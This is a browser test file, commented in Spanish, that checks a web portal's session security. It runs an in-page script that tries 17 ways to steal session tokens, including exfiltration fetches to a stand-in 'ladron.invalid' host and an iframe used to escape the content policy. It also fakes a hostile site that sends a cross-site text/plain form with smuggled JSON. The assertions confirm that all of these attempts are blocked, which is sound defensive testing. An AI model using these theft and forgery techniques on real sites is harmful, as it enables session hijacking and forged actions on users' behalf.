import assert from 'node:assert/strict'
import { createServer } from 'node:http'
import { abrirAcceso, asentar, emitir, fixture } from './supabase-local.mjs'

const tablero='#titulo-solicitudes'
const sesiones=async ctx=>(await ctx.cookies()).filter(c=>c.name.startsWith('__Host-ql-sesion-'))

// Corre dentro de la página con los mismos permisos que un script malicioso.
export async function ataque() {
  const llave=sessionStorage.getItem('ql-llave'), botin={}
  const via=async(nombre,intento)=>{
    let valor
    try{valor=await intento()}catch(e){valor='bloqueado: '+e.name}
    botin[nombre]=JSON.stringify([valor??null,window.canal??null])
  }
  const pedir=async(method,ruta)=>{
    const r=await fetch(ruta,{method,headers:{'x-ql-pestana':llave}})
    return [...r.headers,r.status,await r.text()]
  }
  const pase=async()=>'/avisos?pase='+JSON.parse((await pedir('POST','/avisos')).at(-1)).pase
  const elemento=(etiqueta,datos)=>new Promise(listo=>{
    const e=Object.assign(document.createElement(etiqueta),datos)
    e.onload=()=>listo('cargó '+(e.contentDocument?.documentElement?.outerHTML??''))
    e.onerror=()=>listo('error')
    document.head.append(e)
    setTimeout(()=>listo('sin respuesta'),1500)
  })
  await via('localStorage y sessionStorage',()=>[{...localStorage},{...sessionStorage}])
  await via('document.cookie',()=>document.cookie)
  await via('cookieStore',()=>cookieStore.getAll())
  await via('GET /datos/panel',()=>pedir('GET','/datos/panel'))
  await via('POST /avisos',()=>pedir('POST','/avisos'))
  await via('fetch del Worker',async()=>pedir('GET',await pase()))
  await via('<script>',async()=>elemento('script',{src:await pase()}))
  await via('<iframe>',async()=>elemento('iframe',{src:await pase()}))
  await via('import()',async()=>{await import(await pase())})
  await via('modulepreload como worker',async()=>{
    const url=await pase()
    const carga=await elemento('link',{rel:'modulepreload',as:'worker',href:url})
    await import(url).catch(e=>{throw Object.assign(e,{name:carga+' '+e.name})})
  })
  await via('SharedWorker',async()=>{
    const w=new SharedWorker(await pase())
    return new Promise(r=>{w.onerror=()=>r('error');w.port.onmessage=m=>r(m.data);w.port.start();setTimeout(()=>r('sin respuesta'),1500)})
  })
  await via('service worker',async()=>{await navigator.serviceWorker.register(await pase())})
  await via('service worker con el código de avisos',async()=>{await navigator.serviceWorker.register('/avisos.js')})
  await via('mensajes del Worker',async()=>{
    const w=new Worker(await pase()), vistos=[]
    return new Promise(r=>{
      const cerrar=()=>{w.terminate();r(vistos)}
      let fin=setTimeout(cerrar,10000)
      // Tras el primer mensaje escucha 1.5 s más, por si después se escapa algo.
      w.onmessage=m=>{vistos.push(m.data);clearTimeout(fin);fin=setTimeout(cerrar,1500)}
      w.onerror=e=>vistos.push(e.message)
    })
  })
  await via('conexión directa a Supabase',()=>fetch('http://127.0.0.1:58671/rest/v1/recibos'))
  await via('iframe sin política para salir de la CSP',async()=>{
    const marco=document.createElement('iframe')
    marco.src=document.querySelector('script[src*="/_next/static/"]').src
    document.body.append(marco)
    await new Promise(r=>setTimeout(r,1200))
    return marco.contentWindow.fetch('https://ladron.invalid/?desde=iframe').then(()=>'salió')
  })
  await via('envío a otro servidor',()=>fetch('https://ladron.invalid/?'+llave))
  return botin
}

export async function sesionServidor(browser,origin,login) {
  async function caso(prueba,estado={}) {
    const ctx=await browser.newContext({viewport:{width:1440,height:900},locale:'es-MX'})
    try{
      const {state}=await fixture(ctx)
      Object.assign(state,{active:'rh',...estado})
      const page=await ctx.newPage()
      page.setDefaultTimeout(13000)
      await abrirAcceso(page,origin)
      await login(page)
      await page.waitForSelector(tablero)
      await prueba({page,ctx,state})
    }finally{await ctx.close()}
  }
  const panel=page=>page.waitForResponse(r=>r.url()===origin+'/datos/panel')
  const actualizar=page=>page.getByRole('button',{name:/Actualizar datos/}).first().click()

  async function hostil({page,ctx,state}) {
    const visibles=[]
    page.on('response',r=>{
      if(!r.url().includes('/avisos?pase='))visibles.push(r.text().catch(()=>''))
    })
    const botin=await page.evaluate(ataque)
    assert.equal(Object.keys(botin).length,17)
    const vistos=(await Promise.all(visibles)).join('\n')+JSON.stringify(botin)
    assert(state.tokens.length>=2)
    for(const token of state.tokens)assert(!vistos.includes(token),'un script de la página obtuvo un token')
    assert.match(botin['conexión directa a Supabase'],/bloqueado/)
    assert.match(botin['envío a otro servidor'],/bloqueado/)
    assert.match(botin['iframe sin política para salir de la CSP'],/bloqueado/)
    assert.match(botin['mensajes del Worker'],/^\[\["listo"\],null\]$/)
    // La cookie existe, está cifrada y conserva sus atributos.
    const [c,...otras]=await sesiones(ctx)
    assert.equal(otras.length,0)
    assert.deepEqual([c.httpOnly,c.secure,c.sameSite,c.path],[true,true,'Lax','/'])
    for(const token of state.tokens)assert(!Buffer.from(c.value,'base64url').toString('latin1').includes(token))
  }

  async function otroSitio({page,ctx,state}) {
    state.active='empleado'
    // localhost y 127.0.0.1 son sitios distintos, y ambos locales: Chrome deja pasar la solicitud.
    const sitio=createServer((_,res)=>res.setHeader('content-type','text/html').end('<h1>premio</h1>'))
    await new Promise(listo=>sitio.listen(0,'127.0.0.1',listo))
    sitio.unref()
    const maligno=`http://localhost:${sitio.address().port}/`
    const mala=await ctx.newPage()
    await mala.route(maligno+'**',r=>r.continue())
    await mala.goto(maligno)
    const leido=await mala.evaluate(async portal=>{
      const cuerpo=JSON.stringify({p_inicio:'2027-01-25',p_fin:'2027-01-26'}), r=[]
      for(const init of [{mode:'no-cors'},{headers:{'x-ql-pestana':'A'.repeat(43)}},{}]) {
        r.push(await fetch(portal+'/datos/solicitar_vacaciones',{method:'POST',credentials:'include',body:cuerpo,...init}).then(x=>x.type,()=>'bloqueado'))
      }
      return r
    },origin)
    assert.deepEqual(leido,['bloqueado','bloqueado','bloqueado'])
    // Un formulario text/plain cuyo cuerpo es JSON válido: no pasa por CORS y sí llega al portal.
    const envio=mala.waitForResponse(x=>x.url().startsWith(origin))
    await mala.evaluate(portal=>{
      const f=Object.assign(document.createElement('form'),{method:'post',enctype:'text/plain',action:portal+'/datos/solicitar_vacaciones'})
      f.append(Object.assign(document.createElement('input'),{name:'{"p_inicio":"2027-01-25","p_fin":"2027-01-26","x":"',value:'"}'}))
      document.body.append(f);f.submit()
    },origin)
    assert.equal((await envio).status(),401)
    const lectura=mala.waitForResponse(origin+'/datos/panel')
    await mala.goto(origin+'/datos/panel').catch(()=>{})
    assert.equal((await lectura).status(),401)
    assert.equal(state.send,0,'otro sitio logró registrar una solicitud')
    assert.equal(await page.locator('#salir').count(),1)
  }

  async function renovacion({page,state}) {
    // Cada token dura 30 s y el margen es de 60: toda lectura renueva y la persona no lo nota.
    const antes=state.refreshes
    assert(antes>=1)
    await Promise.all([panel(page),actualizar(page)])
    await page.waitForSelector(tablero)
    assert(state.refreshes>antes)
    assert.deepEqual(await page.locator('main [role=alert]').allInnerTexts(),[])
    state.refreshStatus=503
    await Promise.all([panel(page),actualizar(page)])
    assert.equal(await page.locator('#salir').count(),1,'una caída de Auth expulsó a la persona')
    state.refreshStatus=400
    await Promise.all([panel(page),actualizar(page)])
    await page.waitForSelector('#google')
    assert.equal(await page.locator(tablero).count(),0)
    assert.deepEqual(await page.evaluate(()=>[Object.keys(sessionStorage),document.cookie]),[[],''])
  }

  async function avisos({page,state}) {
    await asentar(state)
    assert.deepEqual([...state.temas.keys()].sort(),['realtime:emp:E10','realtime:rh'])
    const llegada=panel(page), inicio=Date.now()
    emitir(state,'rh')
    await llegada
    assert(Date.now()-inicio<2000,'el aviso en vivo no actualizó el tablero')
  }

  async function dosPestanas({page,ctx,state}) {
    state.active='empleado'
    const otra=await ctx.newPage()
    await abrirAcceso(otra,origin)
    await login(otra)
    await otra.waitForSelector(tablero)
    assert.equal((await sesiones(ctx)).length,2)
    await otra.click('#salir')
    await otra.waitForSelector('#google')
    state.active='rh'
    await Promise.all([panel(page),actualizar(page)])
    await page.waitForSelector(tablero)
  }

  // Each case owns the local auth fixture. Keep simultaneous reads and tabs within a case.
  await caso(hostil)
  await caso(otroSitio)
  await caso(renovacion,{expiresIn:30})
  await caso(avisos)
  await caso(dosPestanas)
  console.log('server session: 17 token theft paths, cross-site writes, renewal, live alert and two tabs OK')
}
